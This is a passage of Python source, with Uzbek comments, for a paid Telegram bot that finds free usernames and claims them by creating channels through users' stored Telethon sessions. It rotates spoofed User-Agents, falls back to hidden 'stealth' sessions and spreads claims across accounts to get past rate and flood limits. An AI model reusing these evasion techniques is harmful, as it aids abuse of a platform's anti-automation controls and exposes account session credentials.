        f"🔢 Miqdor: <b>{qty} ta</b>\n"
        f"💰 To'langan: <b>{total:,} so'm</b>\n\n"
        f"⏳ Bot hozir username qidirishni boshlaydi. Topilgan nomlar sizga xabar qilinadi!",
        parse_mode="HTML"
    )

    # Fon rejimida username qidirish boshlash
    asyncio.create_task(run_sniper(call.bot, user_id, order_id, cat, qty))

# ─── SNIPER ───────────────────────────────────
async def run_sniper(bot, telegram_id, order_id, category, qty):
    """Fon rejimida qidirish va band qilish."""
    await search_sniper(telegram_id, order_id, category)
    
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        async with db.execute("SELECT username FROM search_results WHERE search_id=? ORDER BY LENGTH(username) ASC, id ASC", (order_id,)) as c:
            found = [r[0] for r in await c.fetchall()]
    
    if found:
        # Eng yaxshi 'qty' ta nomni tanlash
        found_qty = min(len(found), qty)
        to_claim = found[:found_qty]
        
        if found_qty < qty:
            # Ortib qolganini qaytarish
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                cur = await db.execute("SELECT price, quantity FROM orders WHERE id=?", (order_id,))
                order_row = await cur.fetchone()
                if order_row:
                    total_price = order_row[0]
                    requested_qty = order_row[1]
                    price_per_item = total_price // requested_qty if requested_qty > 0 else 0
                    refund_amount = (requested_qty - found_qty) * price_per_item
                    await db.execute("UPDATE users SET balance=balance+? WHERE telegram_id=?", (refund_amount, telegram_id))
                    await db.execute("UPDATE orders SET price=?, quantity=? WHERE id=?", (found_qty * price_per_item, found_qty, order_id))
                    await db.commit()
            
            try:
                await bot.send_message(telegram_id, f"⚠️ <b>Diqqat:</b> Siz {qty} ta so'ragan edingiz, lekin faqat {found_qty} ta bo'sh username topildi.\n💸 Ortib qolgan pulingiz balansingizga qaytarildi.", parse_mode="HTML")
            except: pass
            
        await claim_sniper(bot, telegram_id, order_id, to_claim)
    else:
        # Hech narsa topilmadi
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            cur = await db.execute("SELECT price FROM orders WHERE id=?", (order_id,))
            order_row = await cur.fetchone()
            if order_row:
                await db.execute("UPDATE users SET balance=balance+? WHERE telegram_id=?", (order_row[0], telegram_id))
            await db.execute("UPDATE orders SET status='failed' WHERE id=?", (order_id,))
            await db.commit()
        try:
            await bot.send_message(telegram_id, "❌ Afsuski, bo'sh nom topilmadi. Barcha bo'lishi mumkin bo'lgan variantlar band ekan. Pulingiz qaytarildi.")
        except: pass

# ── TELETHON CLIENT CACHE ────────────────────────
_telethon_cache: dict = {}
_active_search_tasks: set = set()
# Har bir sessiya uchun alohida lock — bir vaqtda faqat bitta operatsiya
_session_locks: dict = {}  # {session_string: asyncio.Lock}

def _get_session_lock(session_string: str) -> asyncio.Lock:
    """Sessiya uchun lock qaytaradi yoki yangisini yaratadi."""
    if session_string not in _session_locks:
        _session_locks[session_string] = asyncio.Lock()
    return _session_locks[session_string]

async def _get_fast_client(session_string: str):
    """Keshdan tezkor Telethon client qaytaradi yoki yangisini yaratadi. 15s timeout."""
    from telethon import TelegramClient
    from telethon.sessions import StringSession

    # Himoya: bo'sh yoki None session_string ni rad etamiz
    if not session_string or not session_string.strip():
        raise ValueError("session_string bo'sh yoki None — Telethon client yaratib bo'lmaydi")

    if session_string in _telethon_cache:
        client = _telethon_cache[session_string]
        try:
            if client.is_connected():
                return client
        except Exception:
            pass
        _telethon_cache.pop(session_string, None)

    client = TelegramClient(StringSession(session_string), API_ID, API_HASH)
    try:
        await asyncio.wait_for(client.connect(), timeout=15.0)
    except Exception as e:
        logger.error(f"Telethon connect error: {e}")
        try:
            await client.disconnect()
        except Exception:
            pass
        raise e
    _telethon_cache[session_string] = client
    return client

async def search_sniper(telegram_id: int, search_id: int, category: str, lang: str = 'uz'):
    """Fast Hybrid HTTP + Telethon Verification bilan ultra-tezkor qidiruv."""
    import aiohttp
    found_count = 0
    paid_qty = 1
    charged_amount = 0
    used_free = 0
    # Erkin matnli kategoriya ham ichki ko'rinishga keltiriladi ('custom:<so'z>' va h.k.)
    category = normalize_category(category)

    try:
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            async with db.execute("SELECT paid_qty, charged_amount, used_free FROM search_tasks WHERE id=?", (search_id,)) as c:
                row = await c.fetchone()
                if row:
                    paid_qty = row[0] or 1
                    charged_amount = row[1] or 0
                    used_free = row[2] or 0
                else:
                    async with db.execute("SELECT quantity FROM orders WHERE id=?", (search_id,)) as oc:
                        orow = await oc.fetchone()
                        if orow:
                            paid_qty = orow[0] or 1

        cat_key_for_llm = category.split(':')[0] if ':' in category else category
        targets = generate_usernames(category, lang=lang, limit=5000)

        # Foydalanuvchiga avval ko'rsatilgan nomlarni olamiz (qayta takrorlanmasligi uchun)
        seen_history = set()
        try:
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                async with db.execute(
                    "SELECT sr.username FROM search_results sr JOIN search_tasks st ON sr.search_id = st.id WHERE st.telegram_id=?", 
                    (telegram_id,)
                ) as c:
                    for h_row in await c.fetchall():
                        if h_row and h_row[0]:
                            seen_history.add(h_row[0].strip().lower())
        except Exception as he:
            logger.debug(f"History fetch error: {he}")

        # Generator nomlariga qo'shimcha kombinatsiyalar (qisqa kategoriya uchun qo'shimchalar qo'shmaymiz!)
        extra_targets = []
        # Faqat harfli kategoriyalarda (qisqa/ism/familiya) raqam va pastki chiziqli variantlar yasalmaydi
        # Custom'da generatorning o'zi barcha kombinatsiyalarni yasaydi.
        # Qo'shimcha faqat kategoriyaning asl so'zlariga qo'shiladi ('shophq' → 'shophqhq' bo'lmasligi uchun).
        if cat_key_for_llm not in ('qisqa', 'ism', 'familiya', 'custom'):
            core_targets = [t for t in targets if t.isalpha() and category_fit(t, category, lang) >= 3]
            if lang == 'uz':
                for t in core_targets[:300]:
                    clean_t = t.rstrip('_')
                    for sfx in ['_uz', '_uzb', '777', '01', '700', 'asl_', 'sof_']:
                        cand = f"{clean_t}{sfx}" if not sfx.startswith('asl_') and not sfx.startswith('sof_') else f"{sfx}{clean_t}"
                        if len(cand) <= 10 and 'bekbek' not in cand and 'jonjon' not in cand and 'boyboy' not in cand:
                            extra_targets.append(cand)
            else:
                for t in core_targets[:300]:
                    clean_t = t.rstrip('_')
                    for cand in [
                        f"{clean_t}_bot", f"real_{clean_t}", f"{clean_t}_me", f"the_{clean_t}", f"{clean_t}_pro", f"{clean_t}1",
                        f"{clean_t}99", f"{clean_t}777", f"{clean_t}_vip", f"{clean_t}_tv", f"{clean_t}_top",
                        f"my{clean_t}", f"mr{clean_t}", f"{clean_t}hub", f"{clean_t}lab", f"{clean_t}hq",
                        f"go{clean_t}", f"{clean_t}go", f"{clean_t}x", f"{clean_t}ai", f"neo{clean_t}"
                    ]:
                        if len(cand) <= 10:
                            extra_targets.append(cand)
            random.shuffle(extra_targets)

        # 5-32 belgili va toza Telegram username talablariga moslash
        TELEGRAM_RE = re.compile(r'^[a-zA-Z0-9][a-zA-Z0-9_]{3,30}[a-zA-Z0-9]$')
        all_targets = []
        seen_t = set()
        for u in targets + extra_targets:
            u_clean = str(u).strip().lower()
            if (u_clean not in seen_t
                    and u_clean not in seen_history
                    and 5 <= len(u_clean) <= 32
                    and '__' not in u_clean
                    and not u_clean.startswith('_')
                    and not u_clean.endswith('_')
                    and 'bekbek' not in u_clean
                    and 'jonjon' not in u_clean
                    and bool(TELEGRAM_RE.match(u_clean))):
                seen_t.add(u_clean)
                all_targets.append(u_clean)
        # TEKSHIRISH tartibi: bo'sh bo'lish EHTIMOLI yuqori nomlar BIRINCHI tekshiriladi.
        # (Toza, qisqa va ommabop nomlar Telegram'da deyarli har doim band — ularni
        #  birinchi tekshirsak vaqt behuda ketib, bo'sh nomlar topilmay qoladi.)
        # Natijalar foydalanuvchiga sifat bo'yicha /api/search/results da qayta saralanadi.
        def _free_rank(u: str) -> float:
            r = float(len(u))               # uzunroq = bo'sh bo'lish ehtimoli yuqori
            if any(c.isdigit() for c in u):
                r += 4.0                    # raqamli nomlar ko'proq bo'sh
            if '_' in u:
                r += 3.0                    # pastki chiziqli nomlar ko'proq bo'sh
            return r + random.uniform(0, 2.5)

        def _sort_targets():
            all_targets.sort(key=_free_rank, reverse=True)
        _sort_targets()

        user = await get_user(telegram_id)
        session_string = user["session_string"] if user else None
        stealth_session_used = None

        if not session_string:
            stealth_sessions = os.getenv("STEALTH_SESSIONS", "").split(",")
            stealth_sessions = [s.strip() for s in stealth_sessions if s.strip()]
            if not stealth_sessions and 'STEALTH_SESSIONS' in globals() and STEALTH_SESSIONS:
                stealth_sessions = STEALTH_SESSIONS
            if stealth_sessions:
                session_string = stealth_sessions[0]
                stealth_session_used = session_string

        telethon_client = None
        if session_string:
            try:
                telethon_client = await _get_fast_client(session_string)
            except Exception as e:
                logger.warning(f"Search sniper telethon client error: {e}")
                stealth_sessions = os.getenv("STEALTH_SESSIONS", "").split(",")
                stealth_sessions = [s.strip() for s in stealth_sessions if s.strip()]
                if not stealth_sessions and 'STEALTH_SESSIONS' in globals() and STEALTH_SESSIONS:
                    stealth_sessions = STEALTH_SESSIONS
                if stealth_sessions and stealth_sessions[0] != session_string:
                    try:
                        session_string = stealth_sessions[0]
                        stealth_session_used = session_string
                        telethon_client = await _get_fast_client(session_string)
                    except Exception as se:
                        logger.warning(f"Search sniper stealth telethon client fallback error: {se}")
                        telethon_client = None

        # ── LLM QIDIRUV (AI orqali ma'noli va kategoriyaga mos nomzodlar generatsiya qilish) ──
        cat_key_for_llm = category.split(':')[0] if ':' in category else category
        custom_base = category.split(':', 1)[1].strip() if ':' in category else ''
        
        db_api_key = await get_setting("llm_api_key", os.getenv("LLM_API_KEY", ""))
        llm_results = []
        if db_api_key:
            try:
                logger.info(f"🤖 [AI QIDIRUV] Kategoriya '{category}' uchun AI orqali ma'noli nomzodlar so'ralmoqda...")
                ai_candidates = await llm_generate_candidates(
                    category=cat_key_for_llm,
                    language=lang,
                    base_word=custom_base,
                    theme=custom_base or category,
                    excluded=list(seen_history)[:30]
                )
                if ai_candidates:
                    logger.info(f"🤖 [AI QIDIRUV] AI {len(ai_candidates)} ta sara nomzod generatsiya qildi!")
                    clean_ai = [
                        u for u in ai_candidates 
                        if u not in seen_t and u not in seen_history and 5 <= len(u) <= 10 and bool(TELEGRAM_RE.match(u))
                    ]
                    for cu in clean_ai:
                        seen_t.add(cu)
                    # AI nomzodlari oldinga qo'yiladi (ko'pincha bo'sh bo'lishi uchun maxsus yasalgan),
                    # qolganlari bo'sh-ehtimoli bo'yicha tekshiriladi.
                    all_targets = clean_ai + all_targets
                    rest = all_targets[len(clean_ai):]
                    rest.sort(key=_free_rank, reverse=True)
                    all_targets = clean_ai + rest
            except Exception as ai_err:
                logger.warning(f"AI generatsiya xatosi (statik lug'at bilan davom etiladi): {ai_err}")

        from telethon.tl.functions.account import CheckUsernameRequest
        from telethon.errors import UsernamePurchaseAvailableError, UsernameInvalidError

        req_headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
            'Accept-Language': 'en-US,en;q=0.9',
        }

        start_time = asyncio.get_event_loop().time()
        MAX_SECONDS = 180  # Ko'proq vaqt = ko'proq natija

        found_lock = asyncio.Lock()
        found_usernames_set = set(llm_results) if llm_results else set()

        async def check_via_telethon(uname: str) -> bool:
            if not telethon_client or not telethon_client.is_connected():
                return False
            try:
                res = await asyncio.wait_for(
                    telethon_client(CheckUsernameRequest(uname)),
                    timeout=4.0
                )
                return bool(res is True)
            except Exception as e:
                logger.debug(f"Telethon check error/occupied for @{uname}: {e}")
                return False

        async def check_via_http(http_session, uname: str) -> str:
            try:
                async with http_session.get(
                    f"https://t.me/{uname}",
                    allow_redirects=True,
                    timeout=aiohttp.ClientTimeout(total=2.5),
                    headers={'User-Agent': random.choice(HEADERS_LIST)}
                ) as resp:
                    if resp.status == 429:
                        await asyncio.sleep(0.5)
                        return 'unknown'
                    text = await resp.text()
                    if is_username_occupied_html(text):
                        return 'taken'
                    return 'maybe_free'
            except asyncio.TimeoutError:
                return 'unknown'
            except Exception:
                return 'unknown'

        def _matches_category(uname: str, cat: str) -> bool:
            """Username kategoriyaga mos kelishini tekshirish."""
            if not (5 <= len(uname) <= 10):
                return False
            cat_key = cat.split(':')[0].strip().lower() if ':' in cat else cat.strip().lower()
            if cat_key == 'qisqa':
                # Qisqa noyob: faqat 5-7 harf, hech qanday raqam va pastki chiziq yo'q
                return uname.isalpha() and 5 <= len(uname) <= 7
            elif cat_key == 'turli':
                # Turli ko'rinishdagi: 5-10 belgi, chiroyli kombinatsiyalar
                return 5 <= len(uname) <= 10
            elif cat_key == 'ism':
                return uname.isalpha() and 5 <= len(uname) <= 10
            elif cat_key == 'familiya':
                return uname.isalpha() and 5 <= len(uname) <= 10
            elif cat_key == 'brend':
                return 5 <= len(uname) <= 10
            elif cat_key in ('lavozim', 'kasb'):
                return 5 <= len(uname) <= 10
            elif cat_key == 'custom':
                # O'zim kiritaman: so'zning o'zi yoki unga tegishli kombinatsiya
                # Nomzodlar faqat shu so'z bo'yicha yasaladi (so'zning o'zi, kombinatsiya yoki
                # ma'nodoshi) — so'zni o'z ichiga olganlari category_fit orqali birinchi tekshiriladi.
                return 5 <= len(uname) <= 10
            return 5 <= len(uname) <= 10  # Boshqa kategoriyalar uchun 5-10 belgi kafolatlangan

        async def verify_target(http_session, uname: str):
            nonlocal found_count

            async with found_lock:
                if found_count >= max(25, paid_qty * 5):
                    return
                if uname in found_usernames_set:
                    return

            # ─── KATEGORIYA FILTRI ────────────────────────────────────────
            if not _matches_category(uname, category):
                return

            try:
                # 1. HTTP dastlabki süzgich: Aniq band bo'lsa darhol rad etish
                http_result = await check_via_http(http_session, uname)
                if http_result == 'taken':
                    return

                # 2. Telethon API tasdig'i (agar session bo'lsa)
                is_free = False
                if telethon_client and telethon_client.is_connected():
                    is_free = await check_via_telethon(uname)
                elif http_result == 'maybe_free':
                    # Telethon session yo'q — HTTP natijasiga ishonish
                    is_free = True

                if is_free:
                    async with found_lock:
                        if found_count >= max(25, paid_qty * 5):
                            return
                        if uname in found_usernames_set:
                            return
                        found_usernames_set.add(uname)
                        found_count += 1

                    try:
                        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                            await db.execute(
                                "INSERT OR IGNORE INTO search_results (search_id, username) VALUES (?,?)",
                                (search_id, uname)
                            )
                            await db.commit()
                    except Exception as db_err:
                        logger.error(f"DB insert error for {uname}: {db_err}")
            except Exception as e:
                logger.debug(f"verify_target error for {uname}: {e}")

        async with aiohttp.ClientSession(headers=req_headers) as http_session:
            batch_size = 15  # Rate limit (429) ga tushmaslik uchun optimal parallel soni
            for i in range(0, len(all_targets), batch_size):
                elapsed = asyncio.get_event_loop().time() - start_time
                if elapsed > MAX_SECONDS:
                    logger.info(f"Search {search_id}: time limit reached ({elapsed:.1f}s)")
                    break
                async with found_lock:
                    cur_found = found_count
                if cur_found >= max(25, paid_qty * 5):
                    logger.info(f"Search {search_id}: found enough ({cur_found})")
                    break

                batch = all_targets[i:i+batch_size]
                tasks = [verify_target(http_session, u) for u in batch]
                await asyncio.gather(*tasks, return_exceptions=True)
                await asyncio.sleep(0.1)  # t.me serverini qiynamaslik va 429 cheklovini oldini olish uchun

        logger.info(f"Search {search_id} done. Total found: {found_count}")

    except Exception as e:
        logger.error(f"Search task error: {e}")
    finally:
        if telethon_client:
            try:
                if telethon_client.is_connected():
                    await telethon_client.disconnect()
            except Exception as err:
                logger.debug(f"Error disconnecting telethon_client: {err}")
        if session_string:
            _telethon_cache.pop(session_string, None)
        if stealth_session_used:
            _telethon_cache.pop(stealth_session_used, None)

        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            if found_count == 0:
                async with db.execute("SELECT charged_amount, used_free FROM search_tasks WHERE id=?", (search_id,)) as c:
                    task_info = await c.fetchone()
                    if task_info:
                        charged = task_info[0] or 0
                        ufree = task_info[1] or 0
                        if charged > 0:
                            logger.warning(f"Search {search_id}: 0 results, refunding {charged} so'm to user {telegram_id}")
                            await db.execute("UPDATE users SET balance = balance + ? WHERE telegram_id=?", (charged, telegram_id))
                        if ufree > 0:
                            logger.warning(f"Search {search_id}: 0 results, restoring free_search for user {telegram_id}")
                            await db.execute("UPDATE users SET free_searches = MIN(1, IFNULL(free_searches, 0) + 1) WHERE telegram_id=?", (telegram_id,))
                        await db.commit()

            await db.execute("UPDATE search_tasks SET status='completed' WHERE id=?", (search_id,))
            await db.commit()


async def claim_sniper(bot, telegram_id: int, order_id: int, usernames: list):
    """Foydalanuvchi tanlagan aniq usernamelarni band qiladi."""
    try:
        user = await get_user(telegram_id)
        session_string = user["session_string"]
        
        from telethon import TelegramClient
        from telethon.sessions import StringSession
        from telethon.errors import FloodWaitError
        from telethon.tl.functions.channels import CreateChannelRequest, UpdateUsernameRequest, DeleteChannelRequest
        
        client = TelegramClient(StringSession(session_string), API_ID, API_HASH)
        await client.connect()
        
        claimed = []
        failed_reasons = []
        deferred = []  # FloodWait tufayli keyinga qoldirilganlar
        
        try:
            for username in usernames:
                try:
                    ch = None
                    try:
                        ch = await client(CreateChannelRequest(title=username.capitalize(), about="@usernamechi_bot orqali band qilingan", megagroup=False))
                        ch_id = ch.chats[0].id
                        await client(UpdateUsernameRequest(channel=ch_id, username=username))
                        
                        claimed.append(username)
                        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                            await db.execute("INSERT INTO registered_usernames (order_id, username) VALUES (?,?)", (order_id, username))
                            await db.execute("UPDATE orders SET registered_count=registered_count+1 WHERE id=?", (order_id,))
                            await db.commit()
                    except Exception as inner_e:
                        err_msg = str(inner_e)
                        err_type = type(inner_e).__name__
                        logger.error(f"Claim failed for {username}: {err_type} - {err_msg}")
                        
                        if "UserRestricted" in err_type:
                            human_reason = "Akkauntingiz Telegram tomonidan cheklangan (SpamBlock)"
                        elif "ChannelsAdminPublicTooMuch" in err_type:
                            human_reason = "Sizda maksimal 10 ta ommaviy kanal bor (Limit)"
                        elif "UsernameInvalid" in err_type:
                            human_reason = "Bu nom Telegram qoidalariga zid yoki auksionda"
                        elif "UsernameOccupied" in err_type:
                            human_reason = "Ushbu nom kimgadir tegishli bo'lib ulgurgan"
                        elif "UsernamePurchaseAvailable" in err_type:
                            human_reason = "Bu nom Fragment auksionida pulga sotilmoqda"
                        else:
                            human_reason = f"Telegram ruxsat bermadi ({err_type})"
                            
                        failed_reasons.append(f"@{username} — <b>{human_reason}</b>")
                        
                        if ch:
                            try:
                                await client(DeleteChannelRequest(channel=ch.chats[0].id))
                            except:
                                pass
                        if "ChannelsAdminPublicTooMuch" in err_type:
                            await bot.send_message(telegram_id, "❌ <b>Diqqat:</b> Ommaviy link yaratish limiti tugagan! Telegram ruxsat bermadi.", parse_mode="HTML")
                            break
                    await asyncio.sleep(1)
                except FloodWaitError as e:
                    logger.warning(f"FloodWait during claim: {e.seconds}s for {username}")
                    # Bu va keyingi barcha usernamelarni keyinga qoldirish
                    deferred.append(username)
                    # Qolgan username larni ham deferred ga qo'shish
                    remaining_idx = usernames.index(username) + 1
                    deferred.extend(usernames[remaining_idx:])
                    
                    # FloodWait tugash vaqtini saqlash
                    import time
                    floodwait_until = time.time() + e.seconds
                    import json as _json
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        await db.execute(
                            "UPDATE orders SET floodwait_until=?, pending_usernames=?, status='floodwait' WHERE id=?",
                            (floodwait_until, _json.dumps(deferred), order_id)
                        )
                        await db.commit()
                    
                    # Foydalanuvchiga xabar berish
                    secs = e.seconds
                    if secs >= 3600:
                        time_str = f"{secs // 3600} soat {(secs % 3600) // 60} daqiqa"
                    elif secs >= 60:
                        time_str = f"{secs // 60} daqiqa"
                    else:
                        time_str = f"{secs} soniya"
                    
                    # Foydalanuvchi ismini va tanlangan usernamelarni olish
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        async with db.execute("SELECT user_first_name FROM orders WHERE id=?", (order_id,)) as c:
                            order_row = await c.fetchone()
                        user_first_name = (order_row[0] or "Foydalanuvchi") if order_row else "Foydalanuvchi"
                    
                    usernames_list = "\n".join(f"\u2022 @{u}" for u in deferred)
                    
                    await bot.send_message(
                        telegram_id,
                        f"\u23f3 <b>Hurmatli {user_first_name}!</b>\n\n"
                        f"Telegram cheklovi <b>{time_str}</b> dan keyin ochiladi.\n\n"
                        f"<b>Tanlagan usernamengiz:</b>\n{usernames_list}\n\n"
                        f"\U0001f916 Cheklov ochilishi bilan yuqoridagi usernamelar avtomatik <b>band qilinadi</b> va sizga xabar yuboriladi.\n\n"
                        f"<i>Hech narsani qilishingiz shart emas \u2014 bot o'zi kuzatib boradi.</i>",
                        parse_mode="HTML"
                    )
                    break
                except Exception as e:
                    logger.error(f"Claim xato: {e}")
        finally:
            await client.disconnect()
        
        # Agar deferred bo'lmasa - buyurtmani yakunlash
        if not deferred:
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                await db.execute("UPDATE orders SET status='completed' WHERE id=?", (order_id,))
                
                # Agar hech narsa olinmagan bo'lsa, pulni to'liq qaytarish (refund)
                if len(claimed) == 0:
                    cur = await db.execute("SELECT price FROM orders WHERE id=?", (order_id,))
                    order_row = await cur.fetchone()
                    if order_row and order_row[0]:
                        refund_amount = order_row[0]
                        await db.execute("UPDATE users SET balance=balance+? WHERE telegram_id=?", (refund_amount, telegram_id))
                        
                await db.commit()
                
            msg = f"🎉 <b>Buyurtma yakunlandi!</b>\nJami band qilindi: <b>{len(claimed)} ta</b>\n"
            if claimed:
                msg += "\n".join(f"✅ @{u}" for u in claimed)
            else:
                msg += "❌ Hech qanday nom olinmadi.\n\n<b>Sabablari:</b>\n" + "\n".join(failed_reasons)
                msg += "\n\n<i>To'langan pul balansingizga to'liq qaytarildi (Refund). Boshqa akkaunt bilan urinib ko'ring!</i>"
                
            await bot.send_message(telegram_id, msg, parse_mode="HTML")
        elif claimed:
            # Ba'zilari olingan, ba'zilari deferred
            msg = f"✅ <b>{len(claimed)} ta</b> username band qilindi:\n"
            msg += "\n".join(f"✅ @{u}" for u in claimed)
            msg += f"\n\n⏳ <b>{len(deferred)} tasi</b> blok tugagach avtomatik band qilinadi."
            await bot.send_message(telegram_id, msg, parse_mode="HTML")
            
    except Exception as e:
        logger.error(f"Claim task xato: {e}")
        try:
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                await db.execute("UPDATE orders SET status='failed' WHERE id=?", (order_id,))
                cur = await db.execute("SELECT price FROM orders WHERE id=?", (order_id,))
                order_row = await cur.fetchone()
                if order_row and order_row[0]:
                    await db.execute("UPDATE users SET balance=balance+? WHERE telegram_id=?", (order_row[0], telegram_id))
                await db.commit()
            await bot.send_message(
                telegram_id, 
                f"❌ <b>Band qilishda xatolik yuz berdi:</b>\n<code>{e}</code>\n\n<i>To'langan pul balansingizga qaytarildi. Akkauntingiz ulanishini tekshiring!</i>",
                parse_mode="HTML"
            )
        except Exception:
            pass

async def deferred_claim_loop(bot):
    """Blok muddati o'tgan buyurtmalarni avtomatik band qiladi."""
    from telethon import TelegramClient
    from telethon.sessions import StringSession
    from telethon.errors import FloodWaitError
    from telethon.tl.functions.channels import CreateChannelRequest, UpdateUsernameRequest, DeleteChannelRequest
    import time
    import json as _json
    
    while True:
        try:
            now = time.time()
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                db.row_factory = aiosqlite.Row
                async with db.execute(
                    "SELECT id, telegram_id, price, pending_usernames FROM orders WHERE status='floodwait' AND floodwait_until <= ?",
                    (now,)
                ) as c:
                    due_orders = await c.fetchall()
            
            for order in due_orders:
                order_id = order['id']
                telegram_id = order['telegram_id']
                try:
                    usernames = _json.loads(order['pending_usernames'] or '[]')
                except:
                    usernames = []
                
                if not usernames:
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        await db.execute("UPDATE orders SET status='completed' WHERE id=?", (order_id,))
                        await db.commit()
                    continue
                
                logger.info(f"Deferred claim: order {order_id}, {len(usernames)} usernames")
                
                # Status qayta ko'rib chiqish — hozir band qilishga urinish
                async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                    await db.execute("UPDATE orders SET status='processing', pending_usernames='', floodwait_until=0 WHERE id=?", (order_id,))
                    await db.commit()
                
                # Fon rejimida band qilishni boshlash
                asyncio.create_task(claim_sniper(bot, telegram_id, order_id, usernames))
                
        except Exception as e:
            logger.error(f"Deferred claim loop xato: {e}")
        
        await asyncio.sleep(60)  # Har 60 soniyada tekshirish

async def monitoring_loop(bot):
    """Orqa fonda barcha monitoring_tasks larni yuqori tezlikda poylaydi."""
    from telethon.tl.functions.channels import CreateChannelRequest, UpdateUsernameRequest, DeleteChannelRequest
    from telethon.tl.types import InputChannel
    from telethon.errors import (
        FloodWaitError, ChannelsAdminPublicTooMuchError, 
        UsernameOccupiedError, UsernameInvalidError, 
        UserRestrictedError
    )
    import aiohttp
    import random

    # headers_list o'rniga global HEADERS_LIST ishlatiladi

    global instant_check_queue
    instant_check_queue = asyncio.Queue()

    hdr_idx = 0
    global_429_count = 0          # t.me dan 429 hisoblagich
    claiming_now: set = set()     # Hozir band qilinayotgan username'lar
    session_floodwait: dict = {}  # {session_hash: until_timestamp}
    spamblocked_sessions: set = set()  # SpamBlock bo'lgan sessiyalar
    taken_usernames_cache: dict = {}   # {uname_lower: expiry_ts} — Band/muzlatilgan nomlar keshi (12 soat TTL)
    last_channel_created: dict = {}    # {session_hash: timestamp}
    last_checked_ts: dict = {}         # {uname_lower: last_check_time} — har bir nom uchun oxirgi tekshiruv vaqti
    dynamic_intervals: dict = {}       # {uname_lower: interval_seconds} — dinamik rate limit
    CHECK_INTERVAL = 5.0               # Har bir username minimum 5 soniyada bir tekshiriladi
    last_monitor_log_ts = 0.0          # Monitoring log spamini oldini olish uchun

    async def _claim_username(task_group, uname, http_session):
        """Username bo'shagan — darhol band qilishga urinamiz (alohida task)."""
        nonlocal claiming_now, session_floodwait, spamblocked_sessions, taken_usernames_cache, last_channel_created
        if uname in claiming_now:
            return
        claiming_now.add(uname)
        logger.info(f"🎯 [CLAIM START] @{uname} HTTP bo'sh ko’rindi — Telethon API orqali tasdiqlanmoqda...")
        try:
            # 2-tekshiruv: HTTP orqali hali ham band ekanligini qayta tekshiramiz
            try:
                async with http_session.get(
                    f"https://t.me/{uname}", allow_redirects=True,
                    timeout=aiohttp.ClientTimeout(total=2.0),
                    headers={'User-Agent': HEADERS_LIST[hdr_idx]}
                ) as resp2:
                    text2 = await resp2.text()
                    if is_username_occupied_html(text2):
                        logger.info(f"⚠️ [CLAIM CANCEL] @{uname} 2-tekshiruvda (HTTP) band.")
                        taken_usernames_cache[uname.lower()] = time.time() + 43200  # 12 soat
                        return
            except Exception as e2:
                logger.debug(f"2-tekshiruv xatosi: {e2}")

            # 3-tekshiruv: Telethon CheckUsernameRequest orqali API darajasida QAT'IY tasdiqlash
            _check_client = None
            api_confirmed_free = False
            try:
                from telethon.tl.functions.account import CheckUsernameRequest
                from telethon.errors import UsernamePurchaseAvailableError, UsernameInvalidError
                _first_task = next((t for t in task_group if t.get("session_string")), None)
                if _first_task:
                    _sess_str = _first_task["session_string"]
                    _lock = _get_session_lock(_sess_str)
                    async with _lock:  # Bir vaqtda faqat bitta operatsiya!
                        _check_client = await _get_fast_client(_sess_str)
                        _api_result = await asyncio.wait_for(
                            _check_client(CheckUsernameRequest(uname)),
                            timeout=5.0
                        )
                    if _api_result is True:
                        api_confirmed_free = True
                        logger.info(f"✅ [API CONFIRM] @{uname} Telethon API bo'shligini tasdiqladi — kanal ochilmoqda...")
                    else:
                        logger.info(f"⚠️ [CLAIM CANCEL] @{uname} Telethon API bo'sh emas (False).")
                        taken_usernames_cache[uname.lower()] = time.time() + 7200  # 2 soat
                        return
            except (UsernamePurchaseAvailableError,):
                logger.info(f"💰 [CLAIM CANCEL] @{uname} Fragment auksionida.")
                taken_usernames_cache[uname.lower()] = time.time() + 43200
                return
            except (UsernameInvalidError,):
                logger.info(f"⛔ [CLAIM CANCEL] @{uname} yaroqsiz username.")
                taken_usernames_cache[uname.lower()] = time.time() + 43200
                return
            except Exception as ce:
                logger.debug(f"CheckUsernameRequest failed for @{uname}: {ce}")
                taken_usernames_cache[uname.lower()] = time.time() + 3600
                return
            finally:
                # Client keshda qoladi, faqat disconnect QILMAYMIZ — boshqa operatsiyalar ishlatadi
                pass

            if not api_confirmed_free:
                return

            username_is_taken = False
            valid_sessions_count = 0
            
            for task in task_group:
                if username_is_taken:
                    break
                if not task["session_string"]:
                    continue

                valid_sessions_count += 1
                sess_key = str(hash(task["session_string"]))

                if sess_key in spamblocked_sessions:
                    logger.debug(f"⛔ Sessiya {task['telegram_id']} SpamBlock ekanligi uchun o'tkazildi.")
                    continue

                fw_until = session_floodwait.get(sess_key, 0)
                if fw_until > time.time():
                    remaining = int(fw_until - time.time())
                    logger.debug(f"⏭ Sessiya {task['telegram_id']} FloodWait ({remaining}s) uchun o'tkazildi.")
                    continue

                last_created = last_channel_created.get(sess_key, 0)
                if time.time() - last_created < 5.0:
                    logger.debug(f"⏭ Sessiya {task['telegram_id']} 5s limit sababli kutmoqda.")
                    await asyncio.sleep(5.0 - (time.time() - last_created))

                ch = None
                ch_id = None
                ch_access_hash = None
                client = None
                success = False
                try:
                    logger.info(f"🔑 User {task['telegram_id']} sessiyasi bilan @{uname} uchun kanal ochilmoqda...")
                    client = await _get_fast_client(task["session_string"])
                    
                    last_channel_created[sess_key] = time.time()
                    ch = await client(CreateChannelRequest(
                        title=uname.capitalize(),
                        about="@usernamechi_bot orqali band qilingan",
                        megagroup=False
                    ))
                    ch_id = ch.chats[0].id
